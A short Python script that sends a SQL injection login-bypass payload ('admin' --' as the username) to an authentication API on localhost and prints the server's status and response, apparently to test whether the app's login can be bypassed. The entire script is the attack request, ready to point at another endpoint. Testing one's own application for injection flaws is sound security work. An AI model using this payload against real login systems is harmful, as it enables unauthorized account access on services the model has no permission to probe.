import requests

url = "http://localhost:3000/api/auth/login"

data = {
    "username": "admin' --",
    "password": "[PASSWORD]"
}

response = requests.post(url, json=data)

print("Status:", response.status_code)
print("Respuesta:", response.json())